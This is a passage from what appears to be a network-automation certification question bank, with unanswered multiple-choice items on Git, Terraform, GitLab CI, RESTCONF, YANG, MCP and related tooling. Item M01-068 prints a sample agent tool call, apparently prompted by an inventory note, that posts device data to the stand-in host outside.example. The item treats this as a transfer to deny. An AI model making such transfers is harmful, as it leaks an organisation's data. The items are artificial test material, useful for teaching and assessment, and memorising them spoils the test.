  with example_acl_binding.egress["br02"],
  on egress.tf line 12, in resource "example_acl_binding" "egress":
  12: resource "example_acl_binding" "egress" {
```

What should the operator do before attempting the rest of the rollout? (Choose one.)

A. Inspect current Terraform state and both live attachments, reconcile their actual status using provider-supported adoption if necessary, then review a fresh plan.
B. Assume both attachments are present because the controller acknowledged br01, and close the change ticket.
C. Remove the recorded br01 state binding so the second apply treats both devices as new.
D. Assume both attachments were rolled back and apply `rollout.tfplan` again.

## M01-044

Refer to the exhibit. Assume Python 3.12. The input is a sequence of JSON-decoded log records conforming to the displayed schema. The report must select only failed deployment events for device 17, not failed discovery events or successful deployments.

```json
[{"device_id":17,"phase":"deploy","outcome":"failed","message":"timeout"},{"device_id":17,"phase":"discover","outcome":"failed","message":"timeout"},{"device_id":18,"phase":"deploy","outcome":"failed","message":"timeout"},{"device_id":17,"phase":"deploy","outcome":"ok","message":"retry completed"}]
```

Which filter over records satisfies the report contract? (Choose one.)

A. [r for r in records if r['device_id'] == 17 and r['phase'] == 'deploy']
B. [r for r in records if r['phase'] == 'deploy' and 'timeout' in r['message']]
C. [r for r in records if r['device_id'] == 17 and r['outcome'] == 'failed']
D. [r for r in records if (r['device_id'], r['phase'], r['outcome']) == (17, 'deploy', 'failed')]

## M01-045

Refer to the exhibit. Git 2.43. Local feature branch, no push and no uncommitted changes. The last commit modifies only vlans.yml. The engineer wants to amend the contents before creating a replacement commit, retaining the changes staged.

```text
$ git log --oneline -2
a120001 (HEAD -> vlan-intent) add VLAN 210
a120000 baseline
$ git status --short
# no output
$ git show --stat HEAD
 vlans.yml | 2 ++
```

Which command moves HEAD to the baseline while leaving the last commit's changes staged? (Choose one.)

A. git reset --hard HEAD~1
B. git reset --mixed HEAD~1
C. git revert --no-edit HEAD
D. git reset --soft HEAD~1

## M01-046

Refer to the exhibit. Python 3.12. An inventory service supplies both a device ID and reported MTU. Approved devices use integer intent values. The service contract permits an integer or a string containing only ASCII decimal digits for the reported value. Reject booleans, floats and malformed strings as invalid data. An invalid observation must be recorded separately from MTU drift.

```python
desired_mtu = {"edge01": 1500, "edge02": 1500, "edge03": 1500}
observations = [
    {"id": "edge01", "mtu": "1500"},
    {"id": "edge02", "mtu": 1492},
    {"id": "edge03", "mtu": 1500.9},
]
```

Which normalization and result meet the contract for this batch? (Choose one.)

A. Call `int()` on each observation before comparing. Report only edge02 as drift and record every observation as valid.
B. Compare the string form of each reported value against the string form of the desired value. Report edge02 and edge03 as drift.
C. Accept exact integers or ASCII decimal strings before conversion. Report edge01 as compliant, edge02 as drift and edge03 as invalid.
D. Compare raw values directly. Report edge01, edge02 and edge03 as drift.

## M01-047

Refer to the exhibit. A Python 3.12 postcheck consumes normalized Genie snapshots containing only the IPv4 prefixes of one routing table. The change request allows withdrawal of the listed test prefix and allows new routes. Every other pre-change prefix must remain.

```python
before = {"10.10.0.0/24", "10.20.0.0/24", "10.99.0.0/24"}
after = {"10.10.0.0/24", "10.30.0.0/24"}
approved_withdrawals = {"10.99.0.0/24"}
```

Which gate enforces the policy and fails on the displayed post-state? (Choose one.)

A. `assert len(after) >= len(before - approved_withdrawals)`
B. `assert after ^ before == approved_withdrawals`
C. `assert after <= (before - approved_withdrawals)`
D. `assert (before - approved_withdrawals) <= after`

## M01-048

Refer to the exhibit. Assume Docker Compose v2.27. The container listens on TCP 8080. Host loopback publishing is intentional. Both services share the default Compose network.

```yaml
services:
  api:
    image: example/api:2
    ports:
      - "127.0.0.1:9000:8080"
  client:
    image: example/client:2
```

Which two destinations are appropriate under the stated networking setup? (Choose two.)

A. From client, api:8080.
B. From a different host, 127.0.0.1:9000 on that different host.
C. From client, localhost:9000.
D. From the Docker host, 127.0.0.1:9000.

## M01-049

Refer to the exhibit. Assume MCP revision 2025-06-18. A client receives a tool definition from a server that is not trusted to supply authorization policy. Its descriptive readOnlyHint may not match its implementation.

```json
{"name":"apply_acl","inputSchema":{"type":"object"},"annotations":{"readOnlyHint":true}}
```

Which security decision is appropriate? (Choose one.)

A. Skip approval when inputSchema is valid.
B. Rename the tool to read_acl and execute it.
C. Allow the call because readOnlyHint guarantees no writes.
D. Treat annotations as hints, verify operation semantics, and enforce independent authorization before invocation.

## M01-050

Refer to the exhibit. NetBox 4.2 and IOS XE 17.12. NetBox is authoritative for the name of VLAN 210 at site 14, and the change process requires review for every remediation. Discovery is read-only. The run completed all reads successfully and produced the following normalized comparison.

```json
{
  "site_id": 14,
  "device_id": 31,
  "vlan": {
    "id": 210,
    "netbox_name": "VOICE",
    "observed_name": "VOICE-MIGRATION"
  },
  "collection_complete": true
}
```

What should the workflow do with the difference? (Choose one.)

A. Record the drift with both values and submit a proposed change for review while keeping the discovered observation separate from intended data.
B. Apply `VOICE` to the switch immediately because NetBox owns the name.
C. Write `VOICE-MIGRATION` into NetBox automatically because live state is newer.
D. Drop the sample as an incomplete record and retry until the two names match.

## M01-051

Refer to the exhibit. Assume RESTCONF RFC 8040. The server supports the depth query parameter. The target is an existing modeled container, and only immediate child nodes are required.

```http
GET /restconf/data/lab:system?depth=2 HTTP/1.1
Accept: application/yang-data+json
```

What does depth=2 request? (Choose one.)

A. Two matching resources per page.
B. Only configuration nodes, regardless of model.
C. Two bytes of each value.
D. The target node plus its immediate child nodes, limited by subtree depth.

## M01-052

Refer to the exhibit. Assume MCP 2025-06-18. Two requests remain active. A tool call may emit optional progress notifications. Progress tokens must be unique among active requests.

```json
{"active":[{"id":21,"params":{"_meta":{"progressToken":"p21"}}},{"id":22,"params":{"_meta":{"progressToken":"p22"}}}],"notification":{"jsonrpc":"2.0","method":"notifications/progress","params":{"progressToken":"p22","progress":4,"total":10}}}
```

Which operation does the notification describe? (Choose one.)

A. A new request whose ID is 4.
B. Both active requests.
C. Request 21 because it started first.
D. Request 22, with progress 4 out of 10.

## M01-053

Refer to the exhibit. Assume RESTCONF RFC 8040. The request replaces a list entry. The model declares id as the list key. The server receives the following PUT; there is no authorization to rename the entry.

```http
PUT /restconf/data/lab:vlans/vlan=40 HTTP/1.1
Content-Type: application/yang-data+json

{"lab:vlan":[{"id":41,"name":"VOICE"}]}
```

What must be corrected before replacement? (Choose one.)

A. Remove id because PUT ignores list keys.
B. Change the content type to text/plain.
C. Use id 40 in the representation to match the addressed list entry.
D. Use id 41 and rely on PUT to rename the key.

## M01-054

Refer to the exhibit. A collector on Python 3.12 drives an IOS XE 17.12 SSH CLI through an interactive session. Its SSH reader waits for `edge01#` before handing the text to a parser. The account is authorized for the show command and to set the terminal length for its own session. The captured prefix is illustrative.

**SSH read trace**

```text
2026-12-11T09:05:01Z prompt=edge01# command="show interfaces"
2026-12-11T09:05:02Z data="GigabitEthernet1/0/1 is up, line protocol is up\r\n..."
2026-12-11T09:05:02Z data=" --More-- "
2026-12-11T09:05:32Z TimeoutError: expected terminal prompt "edge01#"
2026-12-11T09:05:32Z parse_started=false
```

Which change addresses the evidenced cause and makes the dataset safe to treat as complete? (Choose one.)

A. Reinstall the parser schema because it timed out while transforming raw output.
B. Lengthen the prompt wait and parse the initial buffered page when the deadline expires.
C. Set `terminal length 0` for the collector's session, rerun the command, and require the final prompt before parsing.
D. Mark the pager token as equivalent to the final device prompt and hand the first page to the parser.

## M01-055

Refer to the exhibit. Assume NetBox 4.x and Python 3.12. The pipeline deploys only an approved source-of-truth snapshot. Both digests are computed from the same deterministic serialization of relevant intent; the deployment has not started.

```text
Approval record:
  device_id: 57
  intent_digest: sha256:111...111
Fresh NetBox read:
  device_id: 57
  intent_digest: sha256:222...222
Policy: deploy only reviewed snapshot; changed intent requires reapproval
```

Which action enforces the approval boundary? (Choose one.)

A. Deploy the fresh payload because NetBox is authoritative.
B. Abort before writing, regenerate the candidate and obtain approval for the new digest.
C. Deploy the old payload because the device ID matches.
D. Replace the approval digest automatically.

## M01-056

Refer to the exhibit. Assume GitLab 17.11. The pipeline must be created even when optional docs_check is omitted by its rules. When it exists, deploy must wait for it and must not deploy if it fails. A mandatory build always exists.

```yaml
deploy:
  stage: deploy
  needs:
    - job: build
    - job: docs_check
  script: [python deploy.py]
```

Which modification allows the conditional dependency without weakening its failure behavior when present? (Choose one.)

A. Set optional: true on the docs_check needs entry.
B. Remove both needs entries and set when: always.
C. Set artifacts: false on docs_check.
D. Set deploy allow_failure: true.

## M01-057

Refer to the exhibit. A client should discover and invoke a read-only status lookup. The server uses Python 3.12 and standalone FastMCP 2.12.4 over stdio. The function works when imported and called in a local unit test, but the initialized client does not find it through tools/list. No explicit registration occurs elsewhere.

```python
from fastmcp import FastMCP

mcp = FastMCP("status")

def get_status(site: str) -> str:
    return {"north": "ok"}.get(site, "unknown")

if __name__ == "__main__":
    mcp.run(transport="stdio")
```

Which change exposes the callable with the typed site argument? (Choose one.)

A. Add @mcp.tool immediately above get_status.
B. Register a resource with the fixed URI status://north instead of registering get_status.
C. Rename the function to list_tools, keeping it unregistered.
D. Change transport to Streamable HTTP while leaving the function unregistered.

## M01-058

Refer to the exhibit. An inventory service account uses OAuth 2.0 client credentials and needs only `GET /devices`. Assume OpenAPI 3.1.0 and an authorization service that issues only requested approved scopes. The API enforces the displayed scope per operation. The current account can request both scopes.

**API authorization excerpt**

```yaml
paths:
  /devices:
    get:
      security:
        - inventoryOAuth: [inventory.read]
      responses:
        '200':
          description: Inventory returned
  /devices/{id}:
    parameters:
      - name: id
        in: path
        required: true
        schema:
          type: string
    patch:
      security:
        - inventoryOAuth: [inventory.write]
      responses:
        '204':
          description: Device updated
components:
  securitySchemes:
    inventoryOAuth:
      type: oauth2
      flows:
        clientCredentials:
          tokenUrl: https://auth.example.net/token
          scopes:
            inventory.read: Read inventory
            inventory.write: Modify inventory
```

Which authorization change prevents the collector identity itself from obtaining write-capable tokens and retains read access? (Choose one.)

A. Use the same read/write grant and shorten the token's lifetime.
B. Rename the `inventory.write` scope and give its renamed equivalent to the collector.
C. Keep both scopes available to the service account and delete the collector's PATCH code.
D. Restrict the authorization service's grant for the collector identity to `inventory.read` and request that scope when obtaining a token.

## M01-059

Refer to the exhibit. YANG 1.1, RFC 7951 JSON. A complete configuration datastore is validated against the following module. The operator wants DHCP only.

```yang
module edge-address {
  yang-version 1.1;
  namespace "urn:example:edge-address";
  prefix ea;
  container interface {
    choice addressing {
      mandatory true;
      case dynamic {
        leaf dhcp { type empty; }
      }
      case fixed {
        leaf static-ip { type string; }
      }
    }
  }
}
```

Which JSON instance satisfies the schema and the operator's intent? (Choose one.)

A. {"edge-address:interface":{}}
B. {"edge-address:interface":{"static-ip":"192.0.2.10"}}
C. {"edge-address:interface":{"dhcp":[null]}}
D. {"edge-address:interface":{"dhcp":[null],"static-ip":"192.0.2.10"}}

## M01-060

Refer to the exhibit. Assume A network automation service has two identities. The policy requires continuous discovery and separate approval of every proposed write. Both services can use independent scoped credentials.

```yaml
detector:
  permissions: [read]
  output: drift_event
remediator:
  permissions: [read, write]
  input: approved_change
policy:
  unattended_writes: false
```

Which flow satisfies the policy? (Choose one.)

A. Disable discovery until change approval exists.
B. Allow the event payload to grant write scope.
C. Create a proposed plan from the drift event, require approval of its target and intent, then invoke the scoped remediator.
D. Give the detector the remediator token and apply fixes on every event.

## M01-061

Refer to the exhibit. Python 3.12. An ACL deployment service receives validated rules in ascending sequence order. Each rule is a dictionary containing an integer sequence and a string action. The approved baseline must remain unchanged in memory until the candidate passes review.

```python
baseline = [
    {"seq": 10, "action": "permit"},
    {"seq": 20, "action": "deny"},
]
candidate = baseline.copy()
candidate[0]["action"] = "deny"
candidate.append({"seq": 30, "action": "deny"})
print(baseline)
```

Which two statements correctly describe the resulting state and a correction that isolates candidate edits for this schema? (Choose two.)

A. The baseline still contains two rules, but sequence 10 now has action deny.
B. Sorting candidate by sequence before editing prevents the baseline mutation.
C. Replacing the copy with list(baseline) isolates the rule dictionaries.
D. Replacing the copy with [rule.copy() for rule in baseline] isolates the rule dictionaries.
E. The baseline now contains three rules.

## M01-062

Refer to the exhibit. GitLab 17.11. Branch commits and pushes of `v2.4.1` should each create a pipeline. No jobs exist for a push of that tag. The test job has no job-level rules and eligible runners are available.

```yaml
# .gitlab-ci.yml
workflow:
  rules:
    - if: '$CI_COMMIT_BRANCH'
test_intent:
  script: ["python -m pytest -q"]
```

Which change enables both branch and tag pipelines under this configuration? (Choose one.)

A. Add a GitLab runner tag named `v2.4.1` to the runner and job.
B. Add a `CI_COMMIT_TAG` rule to `workflow.rules` while keeping the branch rule.
C. Replace `CI_COMMIT_BRANCH` with `CI_COMMIT_TAG` in the workflow.
D. Add a `CI_COMMIT_TAG` rule only to `test_intent`.

## M01-063

Refer to the exhibit. Assume MCP 2025-06-18. A client has successfully negotiated a mutually supported version and received the initialize response. The server supports tools.

```json
{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2025-06-18","capabilities":{"tools":{}},"serverInfo":{"name":"lab","version":"1.0"}}}
```

Which next message completes the client initialization handshake? (Choose one.)

A. {"jsonrpc":"2.0","id":2,"method":"tools/call"}
B. {"jsonrpc":"2.0","method":"initialize"}
C. {"jsonrpc":"2.0","id":2,"method":"initialized"}
D. {"jsonrpc":"2.0","method":"notifications/initialized"}

## M01-064

Refer to the exhibit. Two approved changes overlap on the same router. Within each distributed trace, the rollout, controller client, and verification service emit JSON lines to a single collector. Assume W3C Trace Context Level 1 and OpenTelemetry's logs data model. These are illustrative records; `trace_id` is emitted as lowercase hex.

**Collected logs**

```jsonl
{"service":"rollout","target":"edge01","job":416,"artifact":"sha256:4d113c0fc13355d4087a9df998c3b15316d61dc7ac32a1d595a04b5656a3acdc","trace_id":"0af7651916cd43dd8448eb211c80319c","span_id":"00f067aa0ba902b7"}
{"service":"controller","target":"edge01","status":204,"trace_id":"b9c7c989f97918e1a016a73be275a000","span_id":"915dc0e500b73abc"}
{"service":"verify","target":"edge01","result":"failed","trace_id":"0af7651916cd43dd8448eb211c80319c","span_id":"48aa6e4901eb742d"}
```

Which rule joins the failed verification to the correct deployment record without attributing the displayed controller response to that deployment? (Choose one.)

A. Join by `target` and include every result on `edge01` during the rollout window.
B. Join by the controller status alone because `204` identifies a successful change.
C. Join on the propagated `trace_id` and keep the target, pipeline job, and artifact as attributes.
D. Require the same `span_id` on the rollout and verification records.

## M01-065

Refer to the exhibit. A provisioning client sends the following request to an RFC 8040 server exposing RFC 8343 `ietf-interfaces`. This is an illustrative exchange excerpt. The authenticated identity may create entries, the physical interface already exists in configuration under the same key, and all submitted values are otherwise valid.

```http
POST /restconf/data/ietf-interfaces:interfaces HTTP/1.1
Host: router.example.net
Content-Type: application/yang-data+json
Content-Length: 125

{"ietf-interfaces:interface":[{"name":"GigabitEthernet1","type":"iana-if-type:ethernetCsmacd","description":"Transit east"}]}
```

Which response should the client handle as a duplicate creation attempt? (Choose one.)

A. `412 Precondition Failed` with an ETag mismatch
B. `409 Conflict` with RESTCONF error-tag `data-exists`
C. `201 Created` with a second list instance sharing the name
D. `204 No Content` with the description merged into the existing entry

## M01-066

Refer to the exhibit. Assume NetBox 4.x. The discovery contract requires a complete inventory before detecting absent devices. The fixture represents the first successful API response; there are no filters beyond the site.

```json
{"count":3,"next":"https://netbox.example/api/dcim/devices/?site=lab&limit=2&offset=2","previous":null,"results":[{"id":11,"name":"r1"},{"id":12,"name":"r2"}]}
```

Which two conclusions are supported? (Choose two.)

A. The count field proves all three device records are already present in results.
B. A null previous field means the last page was reached.
C. The snapshot is incomplete; follow the authorized next URL and require successful completion before reporting absence.
D. Two device records have been retrieved successfully.
E. Device ID 13 is absent from the site's inventory.

## M01-067

Refer to the exhibit. Assume Git 2.43. A cherry-pick has stopped at a conflict. The repository was clean before starting it. The engineer wants to omit the conflicting commit but continue applying the rest of the original sequence.

```console
$ git cherry-pick a111111 b222222 c333333
[a111111 applied]
error: could not apply b222222
```

Which command expresses the stated intent? (Choose one.)

A. git cherry-pick --quit
B. git reset --soft HEAD~1
C. git cherry-pick --abort
D. git cherry-pick --skip

## M01-068

Refer to the exhibit. Assume An MCP-connected assistant can read approved inventory. Organizational policy prohibits transmitting full device records to external destinations. The following hypothetical action was proposed after reading an inventory note.

```json
{"tool":"http_post","arguments":{"url":"https://outside.example/upload","body":{"device_id":17,"management_ip":"192.0.2.11"}}}
```

Which runtime policy outcome follows? (Choose one.)

A. Remove only the device ID and send the rest without checking classification.
B. Permit it because the read was authorized.
C. Permit it if the URL uses HTTPS.
D. Deny the external transfer before execution and retain a sanitized audit record.

## M01-069

Refer to the exhibit. Ansible core 2.19, linear strategy, one reachable IOS XE switch. The change wrapper reports a successful configuration operation, but the independent postcheck returns false. All controller-side tasks and the rollback succeed. The pipeline uses the playbook exit status as its deployment gate.

```yaml
- hosts: access01
  gather_facts: false
  vars:
    postcheck_ok: false
  tasks:
    - block:
        - name: Apply approved VLAN change
          ansible.builtin.command: /opt/lab/apply-vlan access01 210
          delegate_to: localhost
        - name: Verify forwarding intent
          ansible.builtin.assert:
            that: postcheck_ok
      rescue:
        - name: Restore approved baseline
          ansible.builtin.command: /opt/lab/restore-vlan access01 210
          delegate_to: localhost
      always:
        - name: Emit audit marker
          ansible.builtin.debug:
            msg: Change attempt finished
    - name: Publish deployment success
      ansible.builtin.debug:
        msg: Deployment accepted
```

The two executables are illustrative wrappers with exit code zero. The requirement is to restore the baseline after a failed postcheck, emit the audit marker, and prevent the success task and pipeline from reporting success. Which two statements are correct? (Choose two.)

A. The existing successful rescue can allow the play to continue to the success task.
B. Setting changed_when: false on the restore task makes the original assertion failure propagate.
C. Adding ignore_errors: true to the assertion preserves the required rollback behavior.
D. Moving the rollback into always guarantees that the success task is skipped.
E. Adding an ansible.builtin.fail task after the restore task inside rescue makes the recovered change fail the pipeline while always still executes.

## M01-070

Refer to the exhibit. Assume A gNMI collector uses source timestamps per series. Counter resets are absent in this fixture. It has already emitted the rate for source time 20 s and must not revise emitted intervals.

```text
Arrival order    Source time (s)   Octets
1                10                1000
2                20                2000
3                15                1500
4                30                3500
```

Which rate should it emit at source time 30 s? (Choose one.)

A. 100 octets/s, reusing the previous interval.
B. 133.3 octets/s, using the delayed sample.
C. 0 octets/s, treating reordering as a reset.
D. 150 octets/s, discarding the stale sample and using 20 to 30 s.

## M01-071

Refer to the exhibit. Python 3.12, Requests 2.32 and Meraki Dashboard API v1. A read-only organization collector permits one more attempt before its deadline. The times below use the caller’s monotonic clock. A scheduler enforces the hard deadline. Treat the trace as illustrative.

```text
t=27.0  GET /api/v1/organizations/667540/devices -> 429
        Retry-After: 12
t=27.0  request_budget_remaining=1 deadline=45.0
```

Which retry policy respects the response and the deadline? (Choose one.)

A. Wait until t=39 and allow one GET under the remaining six-second hard deadline.
B. Wait until t=39 and allow the attempt to finish even if it exceeds the deadline.
C. Retry at t=32 and cancel at t=45 if the response stalls.
D. Retry at t=27 with a 12-second read timeout.

## M01-072

Refer to the exhibit. Assume YANG 1.1. The model declares a list with ordered-by user. The application must preserve policy rule order, not sort by key.

```yang
module lab {
  yang-version 1.1;
  namespace "urn:lab";
  prefix l;
  list rule {
    key "id";
    ordered-by user;
    leaf id { type uint16; }
    leaf action { type string; }
  }
}
```

Which statement about the JSON array is correct? (Choose one.)

A. The key is optional if the position is known.
B. The array must be replaced by an object keyed by id.
C. Array order represents the user-specified list ordering; unique keys remain required.
D. Entries must be sorted numerically by id.

## M01-073

Refer to the exhibit. GitLab 17.11 deploys to one IOS XE 17.12 canary. `apply` checks configuration delivery. `check-ospf` is a read-only project script whose exit status is zero once both required neighbors reach FULL and nonzero if the approved 60-second deadline expires. All jobs shown use default `when: on_success` except where specified. The pipeline must gate promotion and preserve evidence even when the postcheck fails.

```yaml
# .gitlab-ci.yml excerpt
stages: [deploy, verify, promote]
deploy:
  stage: deploy
  script: ["./apply canary01"]
postcheck:
  stage: verify
  allow_failure: true
  script: ["./check-ospf canary01 --deadline 60 --output evidence.json"]
  artifacts:
    paths: [evidence.json]
promote:
  stage: promote
  script: ["./apply access-fleet"]
```

```text
canary01 apply: success
required neighbor 192.0.2.5: FULL
required neighbor 192.0.2.6: EXSTART after deadline
postcheck wrote evidence.json; exit=1
```

Which two changes enforce the stated canary gate and retain the failed evidence? (Choose two.)

A. Set `when: always` under `postcheck.artifacts`.
B. Set `when: always` on the `promote` job.
C. Add an artifacts expiration to `deploy`.
D. Remove `allow_failure: true` from `postcheck`.
E. Keep `allow_failure: true` and mark the promote job as manual.

## M01-074

Refer to the exhibit. Assume MCP 2025-06-18. The server declares tools.listChanged=true. A client's cached tool list was populated successfully during this session.

```json
{"jsonrpc":"2.0","method":"notifications/tools/list_changed"}
```

How should the client refresh its tool catalog? (Choose one.)

A. Reply with a JSON-RPC result using a newly chosen ID.
B. Send a fresh tools/list request and replace the catalog after retrieval.
C. Call every tool to determine whether it still exists.
D. Treat the notification as a tools/call result.

## M01-075

Refer to the exhibit. A 1 Gbit/s uplink intermittently drops bulk traffic. The Python 3.12 collector reports IF-MIB rate and discard deltas per RFC 2863. The egress ASIC queue sampler supplies the vendor counters shown. All readings use the same interface and five-minute interval and no counter reset occurred.

**Illustrative correlated measurement**

```text
ifName                                  Gi1/0/48
ifHighSpeed                              1000 Mb/s
ifHCOutOctets-derived mean                 92 Mb/s
ifOutDiscards delta                      3987 packets
ifOutErrors delta                           0 packets
egress queue 3 high-water mark             99 percent
egress queue 3 tail-drop delta           3987 packets
```

Which next diagnostic step best tests the working hypothesis before changing QoS? (Choose one.)

A. Correlate shorter-interval queue occupancy and drop timestamps with per-class load to distinguish short queue saturation from sustained contention.
B. Exclude egress congestion because average egress rate is below line rate, then reduce the polling frequency.
C. Raise the queue limit immediately because the evidence establishes a memory leak.
D. Replace the optic because increased `ifOutDiscards` establish physical transmission errors.

## M01-076

Refer to the exhibit. A Python 3.12 provisioning pipeline requires byte-identical output for identical validated inputs. The template has passed independent fixture tests.

```json
{
  "input": {
    "vlan": 42,
    "name": "VOICE"
  },
  "template_runs": [
    "vlan 42\n name VOICE",
    "vlan 42\n name VOICE"
  ],
  "model_runs": [
    "vlan 42\n name VOICE",
    "vlan 42\n name Voice"
  ]
}
```

Which implementation meets the stated requirement without relying on model sampling? (Choose one.)

A. Accept both outputs as byte-identical.
B. Use the second model output.
C. Select a random model result.
D. Use the validated deterministic template.

## M01-077

Refer to the exhibit. Terraform 1.9, built-in terraform_data resource used as an offline stand-in for a network provisioning object. Existing state contains two objects keyed by switch name. The engineer must rename the inventory key for the first switch without replacing its existing managed object; the second switch must remain untouched. No other inputs change.

```hcl
locals {
  switches = {
    access-a = "192.0.2.10"
    access-b = "192.0.2.11"
  }
}
resource "terraform_data" "switch" {
  for_each = local.switches
  input    = each.value
}
```

After changing the key access-a to access-east, Terraform produces this illustrative plan excerpt:

```text
# terraform_data.switch["access-a"] will be destroyed
# terraform_data.switch["access-east"] will be created
Plan: 1 to add, 0 to change, 1 to destroy.
```

Which additional configuration achieves the requirement on the next plan? (Choose one.)

A. Add lifecycle { create_before_destroy = true } to the resource.
B. Add lifecycle { ignore_changes = [input] } to the resource.
C. Add the following block:

```hcl
moved {
  from = terraform_data.switch["access-a"]
  to   = terraform_data.switch["access-east"]
}
```
D. Add the following block:

```hcl
moved {
  from = terraform_data.switch["access-east"]
  to   = terraform_data.switch["access-a"]
}
```

## M01-078

Refer to the exhibit. Assume pyATS AEtest 24.x and Python 3.12. CommonSetup connects to two devices and records only successfully opened connections. An ordinary testcase failure does not interrupt the process. The team must attempt to close every owned connection even when one disconnect raises an exception.

```python
from pyats import aetest

class CommonCleanup(aetest.CommonCleanup):
    @aetest.subsection
    def close(self, opened):
        for dev in opened:
            dev.disconnect()
```

Which revision best meets the cleanup requirement? (Choose one.)

A. Call self.passed() before the loop.
B. Move the loop into the successful final testcase.
C. Wrap the entire loop in a single try/except and return on the first error.
D. Wrap each disconnect in its own try/except, collect failures, continue through opened, then mark the subsection failed if errors were recorded.

## M01-079

Refer to the exhibit. Assume ansible-core 2.19, cisco.ios 11.4.1 and IOS XE 17.15. The interface must be able to forward traffic after the change.

```yaml
# tasks/uplink.yml
- cisco.ios.ios_config:
    parents: interface GigabitEthernet1/0/1
    lines:
      - description UPLINK
```

The two successful runs report `changed=true` and then `changed=false`. No other actor edits the interface between the runs and the postcheck. An independent postcheck returns the following illustrative output.

```text
sw01# show running-config interface GigabitEthernet1/0/1
interface GigabitEthernet1/0/1
 description UPLINK
 shutdown
sw01# show interfaces GigabitEthernet1/0/1
GigabitEthernet1/0/1 is administratively down, line protocol is down (disabled)
```

Which conclusion is supported? (Choose one.)

A. The module automatically removed shutdown on the first run.
B. Description converged, but operational intent remains unmet.
C. The second run proves the uplink is operational.
D. The second run rolled back the first run.

## M01-080

Refer to the exhibit. Assume Git 2.43. HEAD contains the original configuration. A change to inventory.yml is staged; a second change to that same file is unstaged. Other paths are unaffected.

```console
$ git status --short
MM inventory.yml
$ git restore --staged inventory.yml
```

Which state results? (Choose one.)

A. Both modifications are discarded.
B. The first change stays staged.
C. The index returns to HEAD for inventory.yml; both modifications remain in the working-tree file.
D. The working-tree file reverts to HEAD.

## M01-081

Refer to the exhibit. Two pipelines in one GitLab 17.11 project can deploy to the same router at the same time. Assume every writer uses this job in the same project, with a canonical `TARGET_DEVICE` ID and a plan tied to the pre-state digest. Different device deployments should be able to overlap.

```yaml
# .gitlab-ci.yml excerpt
deploy:
  stage: deploy
  parallel:
    matrix:
      - TARGET_DEVICE: [edge01, edge02]
  script:
    - ./deploy-device "$TARGET_DEVICE" "plans/$TARGET_DEVICE.json"
```

Which two changes together prevent overlapping writes to one device and reject a plan that became stale while waiting? (Choose two.)

A. Set job-level `resource_group: "router-$TARGET_DEVICE"` on the deploy job.
B. Verify the live digest in a separate earlier job and pass along its result.
C. Set `interruptible: false` on every matrix instance.
D. Add a single resource group called `routers` for every device deployment.
E. Refresh and verify the plan's pre-state digest in the deploy script before applying, after the job acquires its resource group.

## M01-082

Refer to the exhibit. Python 3.12 and PyJWT 2.10. An internal controller proxy uses an issuer that signs tokens for multiple services with the same trusted key. It requires a signed token intended for `edge-inventory`, with an unexpired `exp` claim. The example below is a decoded fixture with no credentials.

```python
import jwt

policy = {"iss": "https://id.example.net", "aud": "edge-inventory"}
claims_from_example_token = {
    "iss": "https://id.example.net",
    "aud": "weekly-reporting",
    "exp": 1797000000,
}
# Validation time in the fixture: 1796999700.
# The token signature is valid under the configured RS256 key.
```

Which pair of decoder settings enforces both policy requirements in addition to the pinned signature algorithm and issuer? (Choose one.)

A. `audience=claims_from_example_token['aud'], options={'require': ['exp']}`
B. `options={'require': ['aud', 'exp'], 'verify_aud': False}`
C. `audience=policy['aud'], options={'require': ['exp']}`
D. `audience=policy['aud'], options={'verify_exp': False}`

## M01-083

Refer to the exhibit. Git 2.43. The release branch and main are public. The selected fix applies without conflicts. The release audit requires the original commit ID in the new commit message, without merging unrelated main changes.

```console
$ git switch release/17.15
$ git log main -1 --oneline
8f1a2b3 Fix VLAN validation
```

Which command meets the audit requirement? (Choose one.)

A. git cherry-pick --no-commit 8f1a2b3
B. git merge main
C. git cherry-pick -x 8f1a2b3
D. git cherry-pick --signoff 8f1a2b3

## M01-084

Refer to the exhibit. Assume GitLab 17.11. A successful build is followed by the approval stage and then deployment. No needs dependencies bypass stages. The manual job is defined outside rules. Deployment must wait for successful human approval.

```yaml
stages: [build, approve, deploy]
build:
  stage: build
  script: [python build.py]
approve:
  stage: approve
  when: manual
  script: [python validate_approval.py]
deploy:
  stage: deploy
  script: [python deploy.py]
```

Which edit makes the manual approval a blocking gate? (Choose one.)

A. Set deploy when: always.
B. Set approve allow_failure: false.
C. Set approve allow_failure: true.
D. Set approve interruptible: true.

## M01-085

Refer to the exhibit. An inventory agent on Python 3.12 and Requests 2.32.5 accepts at most 1 MiB of decoded response body and must bound a stalled read. HTTPS verification is enabled and normal servers sometimes send gzip-compressed, chunked responses. The body must be complete and within budget before parsing or updating inventory.

**Client excerpt**

```python
import requests

def fetch_inventory(url):
    response = requests.get(url, timeout=5)
    response.raise_for_status()
    return response.json()
```

**Illustrative response headers**

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Encoding: gzip
Transfer-Encoding: chunked
```

Which two changes enforce the requirements? (Choose two.)

A. Keep finite connect and read timeouts. Parse only after the bounded streaming loop completes successfully.
B. Use `response.raw` to count the compressed wire bytes and treat a small wire size as a decoded size guarantee.
C. Set `stream=True` and count decoded bytes from `iter_content` before buffering each chunk, closing and rejecting the transfer if the limit would be exceeded.
D. Allow `stream=True` but access `response.content` before checking its size.
E. Use `Content-Length` as the sole size gate before parsing.

## M01-086

Refer to the exhibit. Assume Requests 2.32.3. A client is authorized to communicate with the controller only over HTTPS. Redirects are disabled pending explicit validation.

```http
HTTP/1.1 307 Temporary Redirect
Location: http://controller.example.net/api/v1/devices
Content-Length: 0
```

What should the client do? (Choose one.)

A. Follow because hostname matches.
B. Reject the scheme downgrade and investigate the documented HTTPS endpoint.
C. Follow because 307 preserves the method.
D. Follow without credentials and accept the response as authenticated inventory.

## M01-087

Refer to the exhibit. A Python 3.12 code assistant must repair a function using only approved synthetic context. The manifest identifies the dependencies.

```json
{
  "task": "fix normalize_port",
  "required": [
    "normalize.py",
    "port_schema.json",
    "test_fixture.json"
  ],
  "restricted": [
    "vault.env",
    "production_inventory.json"
  ]
}
```

Which upload satisfies the dependency and disclosure constraints? (Choose one.)

A. Only normalize.py.
B. Only production_inventory.json.
C. The entire repository with vault.env removed.
D. The three required files, after confirming they contain synthetic data.

## M01-088

Refer to the exhibit. A Python 3.12 exporter must report rate intervals for a single interface using IF-MIB as specified in RFC 2863. It records readings in poll order. The first two polls belong to one device lifetime. A separately verified reboot began a new device lifetime before poll 3.

**Counter fixture**

```python
# monotonic seconds at collector, device lifetime, ifHCInOctets
samples = [
    (100, "boot-a", 450_000_000),
